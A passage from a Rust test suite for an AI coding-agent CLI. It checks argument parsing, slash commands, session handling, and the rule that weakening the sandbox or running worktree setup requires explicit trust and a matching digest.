    };
    assert!(filename_check.filenames);
    assert_eq!(
        filename_check.workspace.as_deref(),
        Some(std::path::Path::new("synthetic-project"))
    );
    assert!(!check.filenames);
    assert!(check.workspace.is_none());
    assert!(parse_launch_args([
        "ca",
        "filter",
        "check",
        "--file",
        "page.html",
        "--text",
        "hello",
    ])
    .is_err());
    assert!(parse_launch_args(["ca", "filter"]).is_err());
    assert!(parse_launch_args(["ca", "filter", "unknown"]).is_err());
}

#[test]
fn setup_import_subcommand_uses_the_bounded_preview_shape() {
    assert!(matches!(
        parse_launch_args([
            "ca",
            "import",
            "setup",
            "claude",
            "--path",
            "/tmp/claude",
            "--scope",
            "project",
            "--json",
        ])
        .unwrap(),
        LaunchArgs::SetupImport(_)
    ));
    assert!(
        parse_launch_args(["ca", "import", "setup", "claude", "--path", "/tmp/claude",]).is_err()
    );
}

#[test]
fn audit_command_is_argument_free_and_opens_loading_pager() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# audit command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Audit,
            args: "unexpected".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(state.status_message.as_deref(), Some("Usage: /audit"));
    assert!(!state.audit_requested);

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Audit,
            args: String::new(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.audit_requested);
    assert!(state.pager_open);
    assert!(state.pager_content.contains("Status: SCANNING"));
}

#[test]
fn support_bundle_and_config_explain_commands_are_bounded_and_read_only() {
    use std::os::unix::fs::PermissionsExt;

    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        "[defaults]\nprovider = 'safe'\nmodel = 'local'\n",
    )
    .unwrap();
    std::fs::set_permissions(&config_path, std::fs::Permissions::from_mode(0o600)).unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::SupportBundle,
            args: "unexpected".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(!state.support_bundle_requested);
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("duration"));

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::SupportBundle,
            args: "since=2h".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.support_bundle_requested);
    assert!(state.support_bundle_since.is_some());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Config,
            args: "explain defaults".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.pager_open);
    assert!(state.pager_content.contains("defaults.provider"));
    assert!(!state.pager_content.contains("safe"));
}

#[test]
fn runtime_logs_and_hidden_render_debug_controls_are_safe_and_process_local() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# runtime diagnostics command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let hub = runtime_diagnostics::RuntimeLogHub::new(temp.path().join("logs"), true);
    hub.start().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.runtime_diagnostics = runtime_diagnostics::RuntimeDiagnostics::new(hub);

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Logs,
            args: "component=process".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.pager_open);
    assert!(state.pager_content.contains("run_started"));

    state.pager_open = false;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Logs,
            args: "query=prompt".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(!state.pager_open);
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("invalid log filter"));

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Debug,
            args: "render highlight on".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.debug_render_overlay);
    assert!(
        state
            .runtime_diagnostics
            .render_snapshot()
            .repaint_highlight
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Debug,
            args: String::new(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(state.mode, AgentMode::Debug);
}

#[test]
fn raw_command_is_argument_free_and_requests_native_transcript() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# raw command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Raw,
            args: "unexpected".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(state.status_message.as_deref(), Some("Usage: /raw"));
    assert!(!state.raw_transcript_requested);

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Raw,
            args: String::new(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.raw_transcript_requested);
    assert_eq!(
        state.status_message.as_deref(),
        Some("Opening raw transcript…")
    );
}

#[test]
fn output_full_is_usage_checked_and_cancel_first() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# output command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Output,
            args: String::new(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(state.status_message.as_deref(), Some("Usage: /output full"));

    state.latest_semantic_command = Some(command_output::FullOutputRerun {
        command: "git status --short".into(),
        cwd: temp.path().display().to_string(),
        network_requested: false,
    });
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Output,
            args: "full".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    let confirmation = state.output_full_confirmation.as_ref().unwrap();
    assert!(!confirmation.run_selected);
    assert_eq!(confirmation.rerun.command, "git status --short");
}

#[test]
fn trace_command_manages_status_files_and_cancel_first_deletion() {
    let temp = tempfile::tempdir().unwrap();
    let hub = provider_trace::ProviderTraceHub::new(temp.path().join("traces"), true);
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.provider_trace = Some(hub.clone());

    execute_trace_command(&mut state, "");
    assert!(state.pager_open);
    assert!(state.pager_content.contains("Status: off"));

    execute_trace_command(&mut state, "on");
    let id = hub.status().trace_id.unwrap();
    assert!(hub.status().enabled);
    execute_trace_command(&mut state, "off");
    assert!(!hub.status().enabled);

    execute_trace_command(&mut state, "list");
    assert!(state.pager_content.contains(&id.to_string()));
    execute_trace_command(&mut state, &format!("delete {id}"));
    let confirmation = state.trace_delete_confirmation.as_ref().unwrap();
    assert_eq!(confirmation.trace_id, id);
    assert!(!confirmation.delete_selected);

    apply_trace_delete(&mut state, id);
    assert!(state.trace_delete_confirmation.is_none());
    assert!(hub.list().unwrap().is_empty());

    execute_trace_command(&mut state, "open not-an-id");
    assert_eq!(
        state.status_message.as_deref(),
        Some("Usage: /trace open <id>")
    );
}

#[test]
fn voice_result_inserts_only_an_editable_unicode_safe_draft() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.input = "before🙂after".into();
    state.input_cursor = "before🙂".len();
    state.voice_generation = 4;
    state.voice = Some(voice::VoiceState::ready(4));
    let message_count = state.messages.len();

    assert!(apply_voice_result(
        &mut state,
        Ok(" transcribed ".into()),
        4
    ));
    assert_eq!(state.input, "before🙂 transcribed after");
    assert_eq!(state.messages.len(), message_count);
    assert!(state.current_session.is_none());
    assert!(state.voice.is_none());
}

#[test]
fn stale_or_cancelled_voice_results_never_touch_the_composer() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.input = "keep".into();
    state.input_cursor = 4;
    state.voice_generation = 9;
    state.voice = Some(voice::VoiceState::ready(9));
    assert!(!apply_voice_result(&mut state, Ok("stale".into()), 8));
    assert_eq!(state.input, "keep");

    state.voice = None;
    assert!(!apply_voice_result(&mut state, Ok("cancelled".into()), 9));
    assert_eq!(state.input, "keep");
    assert!(state.messages.is_empty());
}

#[test]
fn service_cli_reserves_only_the_leading_serve_command() {
    let service = parse_launch_args(["ca", "serve", "--stdio", "--profile", "work"])
        .expect("service command should parse");
    let LaunchArgs::Serve(service) = service else {
        panic!("leading serve must select service mode");
    };
    assert!(matches!(
        service.transport,
        crate::service::ServiceTransport::Stdio
    ));
    assert_eq!(
        service.active_profile,
        runtime::ActiveProfile::Named("work".into())
    );

    let LaunchArgs::Standard(prompt) =
        parse_launch_args(["ca", "-p", "serve"]).expect("explicit prompt remains valid")
    else {
        panic!("-p serve must remain a prompt");
    };
    assert_eq!(prompt.one_shot_prompt.as_deref(), Some("serve"));

    let LaunchArgs::Standard(dashboard) =
        parse_launch_args(["ca", "dashboard"]).expect("dashboard command")
    else {
        panic!("ca dashboard must launch the TUI dashboard");
    };
    assert!(dashboard.open_dashboard);
    let LaunchArgs::Standard(flag) =
        parse_launch_args(["ca", "--dashboard"]).expect("dashboard flag")
    else {
        panic!("--dashboard must launch the TUI dashboard");
    };
    assert!(flag.open_dashboard);
    assert!(parse_launch_args(["ca", "serve", "unexpected"]).is_err());

    let listener = parse_launch_args([
        "ca",
        "serve",
        "--listen",
        "127.0.0.1:0",
        "--auth-env",
        "CA_TEST_ATTACH_TOKEN",
    ])
    .expect("loopback listener should parse");
    assert!(matches!(
        listener,
        LaunchArgs::Serve(crate::service::ServiceCliArgs {
            transport: crate::service::ServiceTransport::WebSocket { .. },
            ..
        })
    ));

    let attach = parse_launch_args([
        "ca",
        "attach",
        "ws://127.0.0.1:9777/",
        "--auth-env",
        "CA_TEST_ATTACH_TOKEN",
    ])
    .expect("loopback attach should parse");
    assert!(matches!(attach, LaunchArgs::Attach(_)));
    assert!(parse_launch_args([
        "ca",
        "attach",
        "ws://example.com:9777/",
        "--auth-env",
        "CA_TEST_ATTACH_TOKEN",
    ])
    .is_err());
}

#[test]
fn acp_cli_is_stable_stdio_and_profile_scoped() {
    let LaunchArgs::Acp(acp) =
        parse_launch_args(["ca", "acp", "--profile", "work", "--allow-network"])
            .expect("ACP command should parse")
    else {
        panic!("leading acp must select ACP mode");
    };
    assert_eq!(
        acp.active_profile,
        runtime::ActiveProfile::Named("work".into())
    );
    assert!(acp.allow_network);
    assert!(parse_launch_args(["ca", "acp", "unexpected"]).is_err());

    let LaunchArgs::Standard(prompt) =
        parse_launch_args(["ca", "-p", "acp"]).expect("explicit prompt remains valid")
    else {
        panic!("-p acp must remain a prompt");
    };
    assert_eq!(prompt.one_shot_prompt.as_deref(), Some("acp"));
}

#[cfg(feature = "planner-executor-experiment")]
#[test]
fn feature_gated_broker_flag_is_hidden_and_argument_free() {
    assert!(matches!(
        parse_launch_args([
            "ca",
            crate::reasoning_experiment_protocol::INTERNAL_BROKER_FLAG
        ]),
        Ok(LaunchArgs::ReasoningExperimentBroker)
    ));
    assert!(parse_launch_args([
        "ca",
        crate::reasoning_experiment_protocol::INTERNAL_BROKER_FLAG,
        "unexpected"
    ])
    .is_err());
    assert!(matches!(
        parse_launch_args([
            "ca",
            crate::reasoning_experiment_protocol::INTERNAL_BROKER_PREFLIGHT_FLAG
        ]),
        Ok(LaunchArgs::ReasoningExperimentBrokerPreflight)
    ));
    assert!(parse_launch_args([
        "ca",
        crate::reasoning_experiment_protocol::INTERNAL_BROKER_PREFLIGHT_FLAG,
        "unexpected"
    ])
    .is_err());
    assert!(matches!(
        parse_launch_args([
            "ca",
            crate::reasoning_experiment_protocol::INTERNAL_TOOL_WORKER_FLAG
        ]),
        Ok(LaunchArgs::ReasoningExperimentToolWorker)
    ));
    assert!(parse_launch_args([
        "ca",
        crate::reasoning_experiment_protocol::INTERNAL_TOOL_WORKER_FLAG,
        "unexpected"
    ])
    .is_err());
    assert!(matches!(
        parse_launch_args([
            "ca",
            crate::reasoning_experiment_protocol::INTERNAL_TOOL_WORKER_PREFLIGHT_FLAG
        ]),
        Ok(LaunchArgs::ReasoningExperimentToolWorkerPreflight)
    ));
    assert!(parse_launch_args([
        "ca",
        crate::reasoning_experiment_protocol::INTERNAL_TOOL_WORKER_PREFLIGHT_FLAG,
        "unexpected"
    ])
    .is_err());
}

#[cfg(not(feature = "planner-executor-experiment"))]
#[test]
fn default_build_rejects_the_hidden_broker_flag() {
    assert!(parse_launch_args(["ca", "--internal-reasoning-broker"]).is_err());
    assert!(parse_launch_args(["ca", "--internal-reasoning-broker-preflight"]).is_err());
    assert!(parse_launch_args(["ca", "--internal-reasoning-tool-worker"]).is_err());
    assert!(parse_launch_args(["ca", "--internal-reasoning-tool-worker-preflight"]).is_err());
}

#[test]
fn runtime_cli_reserves_only_the_leading_runtime_command() {
    assert!(matches!(
        parse_launch_args(["ca", "runtime", "list"]).expect("runtime list should parse"),
        LaunchArgs::Runtime(_)
    ));
    assert!(parse_launch_args(["ca", "runtime", "--profile", "bare", "list"]).is_err());
    let LaunchArgs::Standard(prompt) =
        parse_launch_args(["ca", "-p", "runtime"]).expect("explicit prompt remains valid")
    else {
        panic!("-p runtime must remain a prompt");
    };
    assert_eq!(prompt.one_shot_prompt.as_deref(), Some("runtime"));
}

#[test]
fn pricing_cli_reserves_only_the_leading_pricing_command() {
    assert!(matches!(
        parse_launch_args(["ca", "pricing", "status", "--json", "--profile", "work"])
            .expect("pricing status should parse"),
        LaunchArgs::Pricing(_)
    ));
    assert!(parse_launch_args(["ca", "pricing", "unknown"]).is_err());
    let LaunchArgs::Standard(prompt) =
        parse_launch_args(["ca", "-p", "pricing"]).expect("pricing remains a prompt after -p")
    else {
        panic!("-p pricing must remain a prompt");
    };
    assert_eq!(prompt.one_shot_prompt.as_deref(), Some("pricing"));
}

#[test]
fn local_cli_and_process_only_run_flags_are_explicit_and_conflict_safe() {
    assert!(matches!(
        parse_launch_args(["ca", "local", "list"]).expect("local list should parse"),
        LaunchArgs::Local(_)
    ));
    let LaunchArgs::Standard(prompt) =
        parse_launch_args(["ca", "-p", "local"]).expect("local remains a prompt after -p")
    else {
        panic!("-p local must remain a prompt");
    };
    assert_eq!(prompt.one_shot_prompt.as_deref(), Some("local"));

    let cli = parse_cli_args([
        "ca",
        "--local-model",
        "demo",
        "--local-runtime",
        "llama",
        "--local-context-size",
        "8192",
        "--local-startup-timeout",
        "20",
        "-p",
        "hello",
    ])
    .unwrap();
    let options = cli.local_run.unwrap();
    assert_eq!(options.model_id, "demo");
    assert_eq!(options.runtime_id, "llama");
    assert_eq!(options.context_size, 8192);
    assert_eq!(options.startup_timeout, std::time::Duration::from_secs(20));

    for args in [
        vec!["ca", "--local-model", "demo", "-p", "hello"],
        vec![
            "ca",
            "--local-model",
            "demo",
            "--local-runtime",
            "llama",
            "--doctor",
        ],
        vec![
            "ca",
            "--local-model",
            "demo",
            "--local-runtime",
            "llama",
            "--session",
            "saved",
        ],
    ] {
        assert!(parse_cli_args(args).is_err());
    }

    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("config.toml");
    let store = ConfigStore::for_process_only_load(&path, runtime::ActiveProfile::Default);
    assert!(!store.creates_on_load());
    assert!(!store.load().unwrap().providers.is_empty());
    assert!(!path.exists());
}

#[test]
fn update_cli_reserves_only_the_leading_update_command() {
    assert!(matches!(
        parse_launch_args(["ca", "update", "status"]).expect("update status should parse"),
        LaunchArgs::Update(_)
    ));
    let LaunchArgs::Standard(prompt) =
        parse_launch_args(["ca", "-p", "update"]).expect("update remains a prompt after -p")
    else {
        panic!("-p update must remain a prompt");
    };
    assert_eq!(prompt.one_shot_prompt.as_deref(), Some("update"));
}

#[test]
fn cli_parser_preserves_profile_and_positional_prompt_in_either_order() {
    for args in [
        vec!["ca", "--profile", "work", "review", "this", "@Cargo.toml"],
        vec!["ca", "review", "this", "@Cargo.toml", "--profile", "work"],
    ] {
        let cli = parse_cli_args(args).unwrap();
        assert_eq!(
            cli.active_profile,
            runtime::ActiveProfile::Named("work".into())
        );
        assert_eq!(cli.one_shot_prompt.as_deref(), Some("review this"));
        assert_eq!(cli.file_mentions, ["Cargo.toml"]);
    }
}

#[test]
fn headless_contract_flags_preserve_positional_inputs_and_require_explicit_check() {
    for args in [
        vec!["ca", "--check", "review", "this", "@Cargo.toml"],
        vec!["ca", "review", "this", "@Cargo.toml", "--check"],
        vec![
            "ca",
            "--output-schema",
            "schema.json",
            "review",
            "this",
            "@Cargo.toml",
        ],
        vec![
            "ca",
            "review",
            "this",
            "@Cargo.toml",
            "--output-schema",
            "schema.json",
        ],
    ] {
        let cli = parse_cli_args(args).expect("new headless contract flags should parse");
        assert_eq!(cli.one_shot_prompt.as_deref(), Some("review this"));
        assert_eq!(cli.file_mentions, ["Cargo.toml"]);
    }

    assert!(parse_cli_args(["ca", "--check-repair", "-p", "fix it"]).is_err());
    assert!(parse_cli_args(["ca", "--check", "--check-repair", "-p", "fix it"]).is_ok());
    assert!(parse_cli_args(["ca", "--check-converge", "-p", "inspect it"]).is_err());
    let converge =
        parse_cli_args(["ca", "--check", "--check-converge", "-p", "inspect it"]).unwrap();
    assert!(converge.check_converge);
    assert!(!converge.check_converge_unpriced);
    assert!(parse_cli_args([
        "ca",
        "--check",
        "--check-converge-unpriced",
        "-p",
        "inspect it",
    ])
    .is_err());
    assert!(
        parse_cli_args([
            "ca",
            "--check",
            "--check-converge",
            "--check-converge-unpriced",
            "-p",
            "inspect it",
        ])
        .unwrap()
        .check_converge_unpriced
    );
}

#[test]
fn cli_parser_preserves_no_session_and_positional_inputs_in_either_order() {
    for args in [
        vec!["ca", "--no-session", "review", "this", "@Cargo.toml"],
        vec!["ca", "review", "this", "@Cargo.toml", "--no-session"],
    ] {
        let cli = parse_cli_args(args).unwrap();
        assert!(cli.no_session);
        assert_eq!(cli.one_shot_prompt.as_deref(), Some("review this"));
        assert_eq!(cli.file_mentions, ["Cargo.toml"]);
    }
}

#[test]
fn single_turn_is_headless_only_and_process_local() {
    for args in [
        vec!["ca", "--single-turn", "run", "it"],
        vec!["ca", "run", "it", "--single-turn"],
    ] {
        let cli = parse_cli_args(args).unwrap();
        assert!(cli.single_turn);
        assert_eq!(cli.one_shot_prompt.as_deref(), Some("run it"));
    }
    assert!(parse_cli_args(["ca", "--single-turn"]).is_err());
}

#[test]
fn keep_awake_flags_are_process_local_mutually_exclusive_launch_controls() {
    assert_eq!(
        parse_cli_args(["ca", "--keep-awake"]).unwrap().keep_awake,
        Some(true)
    );
    assert_eq!(
        parse_cli_args(["ca", "--no-keep-awake"])
            .unwrap()
            .keep_awake,
        Some(false)
    );
    assert!(parse_cli_args(["ca", "--keep-awake", "--no-keep-awake"]).is_err());
    assert!(parse_cli_args(["ca", "--keep-awake", "--doctor"]).is_err());
    assert!(parse_cli_args(["ca", "--no-keep-awake", "--list-models"]).is_err());
}

#[test]
fn local_automation_flags_are_opt_in_bounded_and_conflict_safe() {
    let session_id = "550e8400-e29b-41d4-a716-446655440000";
    let cli = parse_cli_args([
        "ca",
        "--min-version",
        "0.1.0",
        "--conversation-history-file",
        "history.json",
        "--exclude-workspace-context",
        "--with-diffs",
        "--output-format",
        "jsonl",
        "--printenv",
        "review",
    ])
    .unwrap();
    assert_eq!(cli.min_version.unwrap(), semver::Version::new(0, 1, 0));
    assert_eq!(
        cli.conversation_history_file.as_deref(),
        Some(std::path::Path::new("history.json"))
    );
    assert!(cli.no_session);
    assert!(cli.exclude_workspace_context);
    assert!(cli.with_diffs);
    assert!(cli.printenv);

    let fresh = parse_cli_args(["ca", "--new-session-id", session_id]).unwrap();
    assert_eq!(fresh.new_session_id.unwrap().to_string(), session_id);
    for args in [
        vec!["ca", "--min-version", "1.2", "review"],
        vec!["ca", "--printenv", "review"],
        vec![
            "ca",
            "--conversation-history-file",
            "history.json",
            "--continue",
        ],
        vec!["ca", "--new-session-id", session_id, "--no-session"],
        vec!["ca", "--new-session-id", "not-a-uuid"],
        vec!["ca", "--with-diffs", "--doctor"],
        vec!["ca", "--exclude-workspace-context", "--list-models"],
    ] {
        assert!(parse_cli_args(args).is_err());
    }
}

#[test]
fn caller_session_id_collision_checks_active_and_archive_namespaces() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::with_archive(
        temp.path().join("active"),
        temp.path().join("archive"),
    );
    let mut saved = session::SessionV2::new("saved", "/workspace", "provider", "model", Vec::new());
    let id = saved.id;
    store.save(&mut saved).unwrap();
    assert!(session_id_exists(&store, id).unwrap());
    assert!(!session_id_exists(&store, uuid::Uuid::new_v4()).unwrap());
    let summary = store.list().unwrap().pop().unwrap();
    store.archive(&summary.storage_key, id).unwrap();
    assert!(session_id_exists(&store, id).unwrap());
}

#[test]
fn ephemeral_history_is_validated_without_persisting_an_import() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("history.json");
    let session = session::SessionV2::new(
        "portable",
        "/source",
        "provider",
        "model",
        vec![Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "prior request".into(),
            tool_calls: None,
            thinking: None,
            response_items: Vec::new(),
            timestamp: chrono::Utc::now(),
        }],
    );
    let bytes =
        session_portability::encode_session(&session, session_portability::ExportFormat::Json)
            .unwrap();
    std::fs::write(&path, bytes).unwrap();
    let messages = read_ephemeral_history(&path, temp.path()).unwrap().messages;
    assert_eq!(messages.len(), 1);
    assert_eq!(messages[0].content, "prior request");
    assert!(!temp.path().join("sessions").exists());

    std::fs::write(&path, br#"{"schema":"wrong"}"#).unwrap();
    assert!(read_ephemeral_history(&path, temp.path()).is_err());
}

#[test]
fn plugin_directories_are_repeatable_process_only_and_bare_rejected() {
    let cli = parse_cli_args([
        "ca",
        "--plugin-dir",
        "./first",
        "--plugin-dir",
        "../second",
        "review",
    ])
    .unwrap();
    assert_eq!(
        cli.plugin_dirs,
        [
            std::path::PathBuf::from("./first"),
            std::path::PathBuf::from("../second")
        ]
    );
    assert!(parse_cli_args([
        "ca",
        "--profile",
        "bare",
        "--plugin-dir",
        "./first",
        "review"
    ])
    .is_err());
    assert!(parse_cli_args(["ca", "--plugin-dir", "./first", "--doctor"]).is_err());
    assert!(parse_cli_args(["ca", "--plugin-dir", "./first", "--list-models"]).is_err());
}

#[test]
fn direnv_is_explicit_launch_only_and_bare_rejected() {
    let cli = parse_cli_args(["ca", "--direnv", "review"]).unwrap();
    assert!(cli.direnv);
    assert_eq!(cli.one_shot_prompt.as_deref(), Some("review"));
    assert!(parse_cli_args(["ca", "--profile", "bare", "--direnv", "review"]).is_err());
    assert!(parse_cli_args(["ca", "--direnv", "--doctor"]).is_err());
    assert!(parse_cli_args(["ca", "--direnv", "--list-models"]).is_err());
    assert!(parse_cli_args(["ca", "--direnv", "--test", "case.ca"]).is_err());
    assert!(parse_cli_args(["ca", "--direnv", "--continue", "review"]).is_err());
    assert!(parse_cli_args(["ca", "--direnv", "--resume-list"]).is_err());
    assert!(parse_cli_args(["ca", "--direnv", "--session", "ses_1", "review"]).is_err());
}

#[test]
fn launch_modes_are_process_only_and_conflict_with_resume() {
    let plan = parse_cli_args(["ca", "--plan", "review"]).unwrap();
    assert_eq!(plan.launch_mode, Some(LaunchMode::Plan));
    let ask = parse_cli_args(["ca", "--mode", "ask", "explain"]).unwrap();
    assert_eq!(ask.launch_mode, Some(LaunchMode::Ask));
    assert!(parse_cli_args(["ca", "--mode", "agent", "review"]).is_err());
    assert!(parse_cli_args(["ca", "--plan", "--mode", "ask", "review"]).is_err());
    for args in [
        vec!["ca", "--plan", "--continue"],
        vec!["ca", "--mode", "ask", "--resume-list"],
        vec!["ca", "--mode", "plan", "--session", "ses_1"],
    ] {
        assert_eq!(
            parse_cli_args(args).unwrap_err().kind(),
            clap::error::ErrorKind::ArgumentConflict
        );
    }
}

#[test]
fn sandbox_override_requires_explicit_process_trust_when_weakened() {
    let required = parse_cli_args(["ca", "--sandbox", "required", "review"]).unwrap();
    assert_eq!(
        required.sandbox_override,
        Some(sandbox::SandboxMode::Required)
    );
    for mode in ["policy-only", "off"] {
        assert!(parse_cli_args(["ca", "--sandbox", mode, "review"]).is_err());
        let cli = parse_cli_args(["ca", "--sandbox", mode, "--trust", "review"])
            .expect("explicit process trust permits a weaker launch sandbox");
        assert!(cli.trust);
        assert_eq!(cli.sandbox_override.unwrap().as_str(), mode);
    }
    assert!(parse_cli_args(["ca", "--profile", "bare", "--trust", "review"]).is_err());
    assert!(parse_cli_args(["ca", "--trust", "--continue"]).is_err());
    assert!(parse_cli_args(["ca", "--sandbox", "required", "--continue"]).is_err());
    assert!(parse_cli_args(["ca", "--sandbox", "required", "--resume-list"]).is_err());
    assert!(parse_cli_args(["ca", "--sandbox", "required", "--session", "ses_1"]).is_err());
}

#[test]
fn worktree_launch_flags_validate_fresh_authority_and_exact_digest() {
    let default = parse_cli_args(["ca", "--worktree", "review this"]).unwrap();
    assert_eq!(default.worktree.as_deref(), Some("launch"));
    assert_eq!(default.one_shot_prompt.as_deref(), Some("review this"));

    let digest = "a".repeat(64);
    let named = parse_cli_args([
        "ca",
        "--worktree=feature_1",
        "--worktree-base",
        "main",
        "--worktree-setup-digest",
        &digest,
        "review",
    ])
    .unwrap();
    assert_eq!(named.worktree.as_deref(), Some("feature_1"));
    assert_eq!(named.worktree_base.as_deref(), Some("main"));
    assert_eq!(
        named.worktree_setup_digest.as_deref(),
        Some(digest.as_str())
    );

    for args in [
        vec!["ca", "--worktree=Bad", "review"],
        vec![
            "ca",
            "--worktree=launch",
            "--worktree-base",
            "../bad",
            "review",
        ],
        vec![
            "ca",
            "--worktree=launch",
            "--worktree-setup-digest",
            "short",
            "review",
        ],
        vec![
            "ca",
            "--worktree=launch",
            "--skip-worktree-setup",
            "--worktree-setup-digest",
            &digest,
            "review",
        ],
        vec!["ca", "--worktree=launch", "--continue"],
        vec!["ca", "--profile", "bare", "--worktree=launch", "review"],
        vec!["ca", "--worktree=launch", "--doctor"],
    ] {
        assert!(parse_cli_args(args).is_err());
    }
}

#[tokio::test]
async fn launch_worktree_preserves_supplemental_roots_and_setup_is_digest_bound() {
    fn git(cwd: &std::path::Path, args: &[&str]) {
        let output = std::process::Command::new("git")
            .args(args)
            .current_dir(cwd)
            .env("GIT_AUTHOR_NAME", "CA Test")
            .env("GIT_AUTHOR_EMAIL", "ca@example.invalid")
            .env("GIT_COMMITTER_NAME", "CA Test")
            .env("GIT_COMMITTER_EMAIL", "ca@example.invalid")
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
    }

    let temp = tempfile::tempdir().unwrap();
    let repository = temp.path().join("repository");
    let supplemental = temp.path().join("supplemental");
    std::fs::create_dir_all(&repository).unwrap();
    std::fs::create_dir_all(&supplemental).unwrap();
    git(&repository, &["init", "-q"]);
    std::fs::write(repository.join("tracked.txt"), "base\n").unwrap();
    git(&repository, &["add", "tracked.txt"]);
    git(&repository, &["commit", "-q", "-m", "base"]);
    std::fs::create_dir_all(repository.join(".ca")).unwrap();
    std::fs::write(
            repository.join(".ca/worktrees.toml"),
            "version = 1\n[[steps]]\nname = \"marker\"\nprogram = \"/usr/bin/touch\"\nargs = [\"setup-ok\"]\nsandbox = \"policy-only\"\n",
        )
        .unwrap();
    let repository = std::fs::canonicalize(repository).unwrap();
    let supplemental = std::fs::canonicalize(supplemental).unwrap();
    let mut workspace = workspace::WorkspaceContext::discover(&repository).unwrap();
    workspace.add_root(&supplemental, true).unwrap();
    let paths = runtime::RuntimePaths::from_home(temp.path().join("home"));
    let mut cli = CliArgs {
        worktree: Some("launch".into()),
        worktree_base: Some("HEAD".into()),
        active_profile: runtime::ActiveProfile::Default,
        ..CliArgs::default()
    };
    let launch = create_launch_worktree(&cli, &paths, workspace)
        .await
        .unwrap();
    let record = launch.record.as_ref().unwrap();
    assert_eq!(launch.workspace.primary().unwrap().path, record.path);
    assert_eq!(launch.workspace.roots().len(), 2);
    assert_eq!(launch.workspace.roots()[1].path, supplemental);
    assert!(launch.workspace.roots()[1].read_only);

    let warnings = apply_headless_worktree_setup(&cli, &launch).await.unwrap();
    assert_eq!(warnings.len(), 1);
    assert!(warnings[0].contains("did not match"));
    assert!(!record.path.join("setup-ok").exists());

    cli.worktree_setup_digest = launch.setup.as_ref().map(|preview| preview.digest.clone());
    let warnings = apply_headless_worktree_setup(&cli, &launch).await.unwrap();
    assert_eq!(warnings.len(), 1);
    assert!(warnings[0].contains("did not include --trust"));
    assert!(!record.path.join("setup-ok").exists());

    cli.trust = true;
    assert!(apply_headless_worktree_setup(&cli, &launch)
        .await
        .unwrap()
        .is_empty());
    assert!(record.path.join("setup-ok").is_file());

    let no_setup = LaunchWorktree {
        workspace: launch.workspace.clone(),
        record: launch.record.clone(),
        setup: None,
    };
    let warnings = apply_headless_worktree_setup(&cli, &no_setup)
        .await
        .unwrap();
    assert_eq!(warnings.len(), 1);
    assert!(warnings[0].contains("no setup configuration"));
}

#[test]
